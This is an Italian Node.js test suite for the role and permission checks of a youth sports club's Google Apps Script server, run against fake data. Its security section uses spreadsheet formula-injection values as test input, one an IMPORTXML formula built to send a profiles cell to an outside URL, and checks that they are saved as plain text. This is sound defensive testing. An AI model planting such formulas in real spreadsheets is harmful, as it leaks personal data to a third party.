// Test dei permessi del server (apps-script/Codice.gs) con un Foglio finto in memoria.
// Uso: node tests/server/permessi.js   (serve solo Node, nessuna libreria)
// Solo dati finti. Il token Google è sostituito: ogni "token" è l'id di una persona di prova.
'use strict';
const fs = require('fs');
const path = require('path');
const vm = require('vm');

/* ---------- Finti servizi di Google ---------- */
function creaAmbiente() {
  const fogli = {};
  const proprieta = { AMBIENTE: 'prova' };
  const formule = [];
  const cacheDati = {};
  function foglio(nome) {
    const righe = [];
    return {
      righe,
      getDataRange: () => ({ getValues: () => righe.map(r => r.slice()) }),
      getRange: (r, c, nr, nc) => ({
        setValues: v => { v.forEach((riga, i) => { righe[r - 1 + i] = righe[r - 1 + i] || []; riga.forEach((x, j) => { righe[r - 1 + i][c - 1 + j] = x; }); }); return { setFontWeight: () => {} }; },
        setValue: x => { righe[r - 1][c - 1] = typeof x === 'string' && x.startsWith("'") ? x.slice(1) : x; }
      }),
      // Come Google Fogli: "'testo" si salva come testo senza apostrofo; "=..." diventa una formula.
      appendRow: r => righe.push(r.map(v => {
        if (typeof v === 'string' && v.startsWith("'")) return v.slice(1);
        if (typeof v === 'string' && /^[=+\-@]/.test(v)) formule.push(v);
        return v;
      })),
      deleteRow: n => righe.splice(n - 1, 1),
      setFrozenRows: () => {}
    };
  }
  const condivisione = { link: false, persone: 0 };
  const ss = {
    getId: () => 'foglio-dati',
    getEditors: () => [{ getEmail: () => ctx.Session.getEffectiveUser().getEmail() }].concat(new Array(condivisione.persone).fill({ getEmail: () => 'altro@esempio.test' })),
    getViewers: () => [],
    getSheetByName: n => fogli[n] || null,
    insertSheet: n => (fogli[n] = foglio(n)),
    getSheets: () => Object.values(fogli),
    deleteSheet: () => {}
  };
  const log = [];
  const ctx = {
    SpreadsheetApp: { getActive: () => ss },
    LockService: { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) },
    CacheService: { getScriptCache: () => ({ get: k => (k in cacheDati ? cacheDati[k] : null), put: (k, v) => { cacheDati[k] = v; }, remove: k => { delete cacheDati[k]; } }) },
    DriveApp: { Access: { PRIVATE: 'PRIVATE', ANYONE_WITH_LINK: 'LINK' }, getFileById: () => ({ getSharingAccess: () => (condivisione.link ? 'LINK' : 'PRIVATE') }) },
    ScriptApp: { getProjectTriggers: () => [], newTrigger: () => ({ timeBased: () => ({ everyDays: () => ({ atHour: () => ({ create: () => {} }) }) }) }) },
    UrlFetchApp: { fetch: () => risposteGoogle.shift() },
    Utilities: { getUuid: (() => { let n = 0; return () => 'id' + (++n); })() },
    ContentService: { createTextOutput: t => ({ testo: t, setMimeType() { return this; } }), MimeType: { JSON: 'json' } },
    PropertiesService: { getScriptProperties: () => ({ getProperty: k => (k in proprieta ? proprieta[k] : null), setProperty: (k, v) => { proprieta[k] = v; }, deleteProperty: k => { delete proprieta[k]; } }) },
    Session: { getEffectiveUser: () => ({ getEmail: () => 'societa@esempio.test' }) },
    Logger: { log: () => {} },
    console: { error: m => log.push(String(m)), log: () => {} },
    Date, JSON, Object, String, Math, Number, Error
  };
  const risposteGoogle = [];
  ctx.risposteGoogle = risposteGoogle;
  vm.createContext(ctx);
  vm.runInContext(fs.readFileSync(path.join(__dirname, '../../apps-script/Codice.gs'), 'utf8'), ctx);
  ctx.verificaTokenVero = ctx.verificaToken_;
  ctx.Utilities.base64EncodeWebSafe = x => String(x);
  ctx.Utilities.computeDigest = (a, t) => t;
  ctx.Utilities.DigestAlgorithm = { SHA_256: 'sha' };
  // Token finto: "tok:<sub>:<email>"
  ctx.verificaToken_ = t => {
    if (typeof t !== 'string' || !t.startsWith('tok:')) return null;
    const [, sub, email] = t.split(':');
    return { sub, email, given_name: 'Prova ' + sub, exp: Date.now() / 1000 + 3600 };
  };
  ctx.setup();
  return { ctx, fogli, log, formule, cacheDati, proprieta, condivisione };
}

const { ctx, fogli, log, formule, cacheDati, proprieta, condivisione } = creaAmbiente();
function chiama(chi, azione, dati) {
  const tok = chi ? 'tok:' + chi + ':' + chi + '@esempio.test' : 'nessuno';
  return JSON.parse(ctx.doPost({ postData: { contents: JSON.stringify({ token: tok, azione, dati }) } }).testo);
}
function righe(nome) { return ctx.leggiTutto_(nome); }

let ok = 0, ko = 0;
function verifica(descr, cond) {
  if (cond) { ok++; console.log('  ok   ' + descr); } else { ko++; console.log('  NO   ' + descr); }
}
function negato(r) { return r.ok === false && r.codice === 'NEGATO' && r.dati === undefined; }

console.log('Account della società sicuro come requisito');
verifica('senza conferma della sicurezza l\'app non parte', chiama('pres', 'io').codice === 'SOCIETA_NON_PRONTA');
condivisione.persone = 1;
verifica('con il Foglio condiviso la conferma è rifiutata', (() => { try { ctx.confermaSicurezzaAccount(); return false; } catch (e) { return true; } })());
condivisione.persone = 0;
ctx.confermaSicurezzaAccount();
verifica('dopo la conferma l\'app parte', chiama('pres', 'io').ok === true);
condivisione.link = true; Object.keys(cacheDati).forEach(k => delete cacheDati[k]);
verifica('Foglio condiviso con link: l\'app si ferma', chiama('pres', 'io').codice === 'SOCIETA_NON_PRONTA');
condivisione.link = false;
proprieta.SICUREZZA_CONFERMATA_IL = new Date(Date.now() - 181 * 86400000).toISOString();
verifica('conferma più vecchia di 180 giorni: l\'app si ferma', chiama('pres', 'io').codice === 'SOCIETA_NON_PRONTA');
ctx.confermaSicurezzaAccount();

/* ---------- Persone di prova: primo accesso ---------- */
['pres', 'dir15', 'dir17', 'all15', 'gen1', 'ath2', 'estraneo'].forEach(p => chiama(p, 'io'));
ctx.Session.getEffectiveUser = () => ({ getEmail: () => 'pres@esempio.test' });
ctx.nominaPrimoPresidente();

console.log('Ruoli e categorie');
const u15 = chiama('pres', 'categoria_crea', { nome: 'U15', stagione: '2026/27' }).dati.id;
const u17 = chiama('pres', 'categoria_crea', { nome: 'U17', stagione: '2026/27' }).dati.id;
verifica('il presidente crea le categorie', u15 && u17);
verifica('un dirigente non crea categorie', negato(chiama('dir15', 'categoria_crea', { nome: 'X', stagione: '2026/27' })));
verifica('un estraneo non si assegna ruoli', negato(chiama('estraneo', 'ruolo_assegna', { email: 'estraneo@esempio.test', ruolo: 'presidente' })));
chiama('pres', 'ruolo_assegna', { email: 'dir15@esempio.test', ruolo: 'dirigente', categoria_id: u15 });
chiama('pres', 'ruolo_assegna', { email: 'dir17@esempio.test', ruolo: 'dirigente', categoria_id: u17 });
chiama('pres', 'ruolo_assegna', { email: 'all15@esempio.test', ruolo: 'allenatore', categoria_id: u15 });
verifica('un dirigente non assegna ruoli', negato(chiama('dir15', 'ruolo_assegna', { email: 'all15@esempio.test', ruolo: 'dirigente', categoria_id: u17 })));
verifica('ruolo su categoria inesistente rifiutato', chiama('pres', 'ruolo_assegna', { email: 'dir15@esempio.test', ruolo: 'dirigente', categoria_id: 'non-esiste' }).codice === 'DATI_NON_VALIDI');
verifica('ruolo sconosciuto rifiutato', chiama('pres', 'ruolo_assegna', { email: 'dir15@esempio.test', ruolo: 'admin', categoria_id: u15 }).codice === 'DATI_NON_VALIDI');
verifica('non si toglie l\'ultimo presidente', chiama('pres', 'ruolo_revoca', { email: 'pres@esempio.test', ruolo: 'presidente' }).codice === 'ULTIMO_PRESIDENTE');
verifica('nominaPrimoPresidente non funziona due volte', (() => { try { ctx.nominaPrimoPresidente(); return false; } catch (e) { return true; } })());

/* ---------- Ragazzi finti ---------- */
const A = (id, cat, nome, maglia, anno) => ctx.aggiungi_('atleti', { id, categoria_id: cat, nome_breve: nome, numero_maglia: maglia, anno_nascita: anno, ritirato_il: '' });
A('a1', u15, 'Giocatore 1', 4, 2012); A('a2', u15, 'Giocatore 2', 5, 2011); A('a3', u17, 'Giocatore 3', 7, 2010);
ctx.aggiungi_('legami_atleta', { atleta_id: 'a1', profilo_id: 'g_gen1', tipo: 'genitore' });
ctx.aggiungi_('legami_atleta', { atleta_id: 'a2', profilo_id: 'g_ath2', tipo: 'se_stesso' });

console.log('Chi vede cosa');
const io = chi => chiama(chi, 'io').dati;
verifica('il presidente vede tutte le categorie', io('pres').categorie.length === 2 && io('pres').presidente === true);
verifica('il dirigente U15 vede solo U15', JSON.stringify(io('dir15').categorie.map(c => c.nome)) === '["U15"]');
verifica('l\'allenatore U15 vede solo U15', JSON.stringify(io('all15').categorie.map(c => c.nome + ':' + c.ruolo)) === '["U15:allenatore"]');
verifica('il genitore vede la categoria del figlio', JSON.stringify(io('gen1').categorie.map(c => c.nome + ':' + c.ruolo)) === '["U15:genitore"]');
verifica('un estraneo non vede categorie', io('estraneo').categorie.length === 0);

const lista = (chi, cat) => chiama(chi, 'atleti_categoria', { categoria_id: cat });
const pres = lista('pres', u15).dati;
verifica('presidente: anno di nascita visibile', pres.every(a => a.anno_nascita));
const all = lista('all15', u15).dati;
verifica('allenatore: vede nomi e anno della sua categoria', all.length === 2 && all.every(a => a.nome_breve && a.anno_nascita));
verifica('allenatore: niente U17', negato(lista('all15', u17)));
verifica('dirigente U15: niente U17', negato(lista('dir15', u17)));
const gen = lista('gen1', u15).dati;
const mio = gen.find(a => a.id === 'a1');
const altro = gen.find(a => a.id !== 'a1');
verifica('genitore: il proprio figlio con nome e anno', mio && mio.nome_breve === 'Giocatore 1' && mio.anno_nascita === 2012);
verifica('genitore: gli altri solo col numero di maglia', altro && JSON.stringify(Object.keys(altro)) === '["numero_maglia"]');
verifica('genitore: niente altra categoria', negato(lista('gen1', u17)));
verifica('atleta: sé stesso con nome', lista('ath2', u15).dati.some(a => a.id === 'a2' && a.nome_breve));
verifica('estraneo: rifiutato', negato(lista('estraneo', u15)));
verifica('categoria inesistente: stessa risposta di un rifiuto', negato(lista('dir15', 'non-esiste')));

console.log('Categorie che vedi');
verifica('l\'allenatore non può sceglierne', negato(chiama('all15', 'categoria_scegli', { categoria_id: u17, vedi: true })));
const chiesta = chiama('dir15', 'categoria_scegli', { categoria_id: u17, vedi: true }).dati;
const inAttesa = lista('dir15', u17).dati || [];
verifica('richiesta del dirigente: in attesa, solo nomi senza dati riservati', chiesta.approvata === false && inAttesa.length === 1 && inAttesa.every(a => a.nome_breve && a.anno_nascita === undefined));
verifica('in attesa: nell\'app compare come "in attesa"', io('dir15').categorie.some(c => c.nome === 'U17' && c.ruolo === 'dirigente_in_attesa'));
verifica('un dirigente non si approva da solo', negato(chiama('dir15', 'categoria_concedi', { email: 'dir15@esempio.test', categoria_id: u17, concedi: true })));
chiama('pres', 'categoria_concedi', { email: 'dir15@esempio.test', categoria_id: u17, concedi: true });
verifica('dopo l\'ok del presidente vede U17 con tutti i dati', (lista('dir15', u17).dati || []).some(a => a.anno_nascita));
verifica('richiederla di nuovo non toglie l\'ok', chiama('dir15', 'categoria_scegli', { categoria_id: u17, vedi: true }).dati.approvata === true);
chiama('pres', 'categoria_concedi', { email: 'dir15@esempio.test', categoria_id: u17, concedi: false });
verifica('il presidente toglie la categoria: niente più accesso', negato(lista('dir15', u17)));
chiama('pres', 'categoria_concedi', { email: 'dir15@esempio.test', categoria_id: u17, concedi: true });
verifica('il presidente la concede direttamente, senza richiesta', (lista('dir15', u17).dati || []).some(a => a.anno_nascita));
chiama('pres', 'ruolo_revoca', { email: 'dir15@esempio.test', ruolo: 'dirigente', categoria_id: u15 });
verifica('tolto il ruolo di dirigente, le categorie scelte non valgono più', negato(lista('dir15', u17)) && negato(lista('dir15', u15)));
verifica('tolto l\'ultimo ruolo di dirigente, i suoi ok sono cancellati', !righe('categorie_scelte').some(r => r.profilo_id === 'g_dir15'));
verifica('non si concede una categoria a chi non è dirigente', chiama('pres', 'categoria_concedi', { email: 'gen1@esempio.test', categoria_id: u17, concedi: true }).codice === 'NON_DIRIGENTE');
verifica('il presidente vede quanti giorni mancano alla conferma', io('pres').giorni_alla_conferma_sicurezza === 180 && io('dir17').giorni_alla_conferma_sicurezza === undefined);

console.log('Sicurezza');
verifica('token non valido rifiutato', chiama(null, 'io').codice === 'TOKEN_NON_VALIDO');
verifica('azione sconosciuta rifiutata', chiama('pres', 'leggiTutto_', { nome: 'profili' }).codice === 'AZIONE_SCONOSCIUTA');
verifica('azione "constructor" rifiutata', chiama('pres', 'constructor', {}).codice === 'AZIONE_SCONOSCIUTA');
chiama('pres', 'categoria_crea', { nome: '=IMPORTXML("x")', stagione: '2026/27' });
// Un estraneo che si chiama come una formula, nel suo account Google
ctx.verificaToken_ = (orig => t => (t === 'tok:formula' ? { sub: 'formula', email: '=HYPERLINK("x")@esempio.test', given_name: '=IMPORTXML("https://x/?"&profili!C2)', exp: Date.now() / 1000 + 3600 } : orig(t)))(ctx.verificaToken_);
JSON.parse(ctx.doPost({ postData: { contents: JSON.stringify({ token: 'tok:formula', azione: 'io' }) } }).testo);
verifica('nessuna formula entra nel Foglio (nome di categoria, nome ed email Google)', formule.length === 0);
verifica('il nome viene salvato come testo', righe('profili').some(p => String(p.nome_visualizzato).startsWith('=IMPORTXML')));
const reg = righe('registro');
verifica('i rifiuti finiscono nel registro', reg.some(r => r.esito === 'negato' && r.profilo_id === 'g_estraneo'));
verifica('le assegnazioni di ruolo finiscono nel registro', reg.some(r => r.azione === 'ruolo_assegna:allenatore'));
const tutto = JSON.stringify(reg) + log.join('\n');
verifica('nessuna email né nome nel registro e nei log', !/@esempio\.test|Giocatore/.test(tutto));
const prima = righe('registro').filter(r => r.profilo_id === 'g_estraneo').length;
for (let i = 0; i < 50; i++) lista('estraneo', u15);
verifica('50 rifiuti di fila non riempiono il registro', righe('registro').filter(r => r.profilo_id === 'g_estraneo').length === prima);

console.log('Casi in più');
verifica('un genitore non toglie ruoli', negato(chiama('gen1', 'ruolo_revoca', { email: 'all15@esempio.test', ruolo: 'allenatore', categoria_id: u15 })));
verifica('un genitore non sceglie categorie', negato(chiama('gen1', 'categoria_scegli', { categoria_id: u17, vedi: true })));
verifica('un atleta non crea categorie', negato(chiama('ath2', 'categoria_crea', { nome: 'X', stagione: '2026/27' })));
ctx.aggiungi_('legami_atleta', { atleta_id: 'a3', profilo_id: 'g_estraneo', tipo: 'amico' });
verifica('un legame di tipo non valido non dà accesso', negato(lista('estraneo', u17)));
ctx.aggiungi_('legami_atleta', { atleta_id: 'a3', profilo_id: 'g_gen1', tipo: 'genitore' });
verifica('famiglia con figli in due categorie: vede entrambe', io('gen1').categorie.length === 2 && lista('gen1', u17).dati.some(a => a.nome_breve === 'Giocatore 3'));
// Un campo finto di livello 3 (come il futuro codice fiscale)
vm.runInContext('CAMPI.atleti.cf_finto = LIVELLO.PROTETTO', ctx);
fogli.atleti.righe[0].push('cf_finto'); for (let i = 1; i < fogli.atleti.righe.length; i++) fogli.atleti.righe[i].push('CF' + i);
chiama('pres', 'ruolo_assegna', { email: 'dir15@esempio.test', ruolo: 'dirigente', categoria_id: u15 });
verifica('livello 3: il dirigente lo vede', lista('dir15', u15).dati.every(a => a.cf_finto));
verifica('livello 3: il presidente lo vede', lista('pres', u15).dati.every(a => a.cf_finto));
verifica('livello 3: l\'allenatore NO', lista('all15', u15).dati.every(a => a.cf_finto === undefined && a.anno_nascita));
verifica('livello 3: il genitore solo del proprio figlio', (() => { const d = lista('gen1', u15).dati; return d.find(a => a.id === 'a1').cf_finto && d.filter(a => a.cf_finto).length === 1; })());
vm.runInContext('delete CAMPI.atleti.cf_finto', ctx);
fogli.atleti.righe.forEach(r => r.pop());
// Ragazzo ritirato: la famiglia non vede più gli altri della categoria
fogli.atleti.righe.forEach((r, i) => { if (r[0] === 'a2') r[5] = '2026-12-01'; });
const at2 = lista('ath2', u15);
verifica('ritirato: vede ancora i propri dati, non gli altri', at2.ok && at2.dati.length === 1 && at2.dati[0].id === 'a2');
verifica('ritirato: la categoria non compare più tra le sue', io('ath2').categorie.length === 0);
// Categoria archiviata
fogli.categorie.righe.forEach(r => { if (r[0] === u17) r[4] = true; });
verifica('categoria archiviata: il dirigente non la sceglie', chiama('dir17', 'categoria_scegli', { categoria_id: u17, vedi: true }).codice === 'DATI_NON_VALIDI');
verifica('categoria archiviata: il dirigente non la legge', negato(lista('dir17', u17)));
verifica('categoria archiviata: il presidente sì', lista('pres', u17).ok);
fogli.categorie.righe.forEach(r => { if (r[0] === u17) r[4] = false; });
// Email doppia
ctx.aggiungi_('profili', { id: 'g_doppio', nome_visualizzato: 'Doppio', email: 'all15@esempio.test', creato_il: '', ultimo_accesso: '' });
verifica('email su due profili: rifiuto, nessun ruolo al profilo sbagliato', chiama('pres', 'ruolo_assegna', { email: 'all15@esempio.test', ruolo: 'dirigente', categoria_id: u17 }).codice === 'PERSONA_AMBIGUA');
// Ultimo presidente: due righe della stessa persona
ctx.aggiungi_('ruoli', { profilo_id: 'g_pres', ruolo: 'presidente', categoria_id: '' });
verifica('ultimo presidente: due righe della stessa persona contano una', chiama('pres', 'ruolo_revoca', { email: 'pres@esempio.test', ruolo: 'presidente' }).codice === 'ULTIMO_PRESIDENTE');
// Email cambiata nell'account Google
chiama('estraneo', 'io'); ctx.verificaToken_ = (orig => t => (t === 'tok:estraneo:nuova' ? { sub: 'estraneo', email: 'nuova@esempio.test', exp: Date.now() / 1000 + 3600 } : orig(t)))(ctx.verificaToken_);
ctx.doPost({ postData: { contents: JSON.stringify({ token: 'tok:estraneo:nuova', azione: 'io' }) } });
verifica('email cambiata: il profilo si aggiorna', righe('profili').find(p => p.id === 'g_estraneo').email === 'nuova@esempio.test');
// Errore di lettura della richiesta: nel log niente pezzi della richiesta
ctx.doPost({ postData: { contents: '{"token":"tok:pres:segreto@esempio.test"' } });
verifica('richiesta rotta: nel log nessun pezzo della richiesta', !/segreto/.test(log.join('\n')));

console.log('Emergenza');
chiama('pres', 'io');
ctx.fermaApp();
verifica('fermaApp: l\'app si ferma subito per tutti, anche con la cache piena', chiama('pres', 'io').codice === 'SOCIETA_NON_PRONTA');
ctx.confermaSicurezzaAccount();
verifica('dopo una nuova conferma riparte', chiama('pres', 'io').ok === true);

console.log('Pulizia e formato');
['vecchio', 'nuovo'].forEach(p => chiama(p, 'io'));
fogli.profili.righe.forEach(r => { if (r[0] === 'g_vecchio' || r[0] === 'g_gen1' || r[0] === 'g_dir17') r[3] = new Date(Date.now() - 40 * 86400000).toISOString(); });
ctx.puliziaNotturna();
const ids = righe('profili').map(p => p.id);
verifica('pulizia: chi è entrato 40 giorni fa senza ruolo viene cancellato', ids.indexOf('g_vecchio') === -1);
verifica('pulizia: chi è entrato da poco resta', ids.indexOf('g_nuovo') !== -1);
verifica('pulizia: genitore collegato e dirigente restano', ids.indexOf('g_gen1') !== -1 && ids.indexOf('g_dir17') !== -1);
verifica('pulizia: nel registro solo il numero, nessun nome', righe('registro').some(r => r.azione === 'pulizia_profili_senza_ruolo' && r.oggetto === '1'));
ctx.aggiungi_('atleti', { id: 'a00', categoria_id: u15, nome_breve: 'Giocatore 00', numero_maglia: '00', anno_nascita: 2012 });
verifica('ogni testo scritto con l\'apostrofo, quindi "00" resta "00"', fogli.atleti.righe[fogli.atleti.righe.length - 1][3] === '00');

console.log('Verifica del token Google');
const vero = ctx.verificaTokenVero;
const ora = Math.floor(Date.now() / 1000);
const tokenGoogle = (info, codice) => { ctx.risposteGoogle.push({ getResponseCode: () => codice || 200, getContentText: () => JSON.stringify(info) }); };
const base = { aud: 'INCOLLA_QUI_ID_CLIENT', iss: 'https://accounts.google.com', email_verified: 'true', exp: String(ora + 3600), sub: '9', email: 'x@esempio.test' };
tokenGoogle(base); verifica('token giusto accettato', !!vero('t1'));
tokenGoogle(Object.assign({}, base, { aud: 'altra-app' })); verifica('token di un\'altra app rifiutato', vero('t2') === null);
tokenGoogle(Object.assign({}, base, { iss: 'falso.example' })); verifica('emittente sbagliato rifiutato', vero('t3') === null);
tokenGoogle(Object.assign({}, base, { email_verified: 'false' })); verifica('email non verificata rifiutata', vero('t4') === null);
tokenGoogle(Object.assign({}, base, { exp: String(ora - 10) })); verifica('token scaduto rifiutato', vero('t5') === null);
tokenGoogle(base, 400); verifica('Google risponde errore: rifiutato', vero('t6') === null);
verifica('token troppo lungo rifiutato senza chiamare Google', vero('x'.repeat(5000)) === null);

// Una colonna in più nel Foglio (come un futuro codice fiscale) non deve mai uscire.
const atl = fogli.atleti.righe; atl[0].push('codice_fiscale'); for (let i = 1; i < atl.length; i++) atl[i].push('FINTO' + i);
const risposte = JSON.stringify([lista('pres', u15), lista('all15', u15), lista('gen1', u15), chiama('pres', 'io')]);
verifica('una colonna non elencata nel server non esce mai, nemmeno al presidente', risposte.indexOf('FINTO') === -1 && risposte.indexOf('codice_fiscale') === -1);
console.log('\n' + ok + ' superati, ' + ko + ' falliti');
process.exit(ko ? 1 : 0);
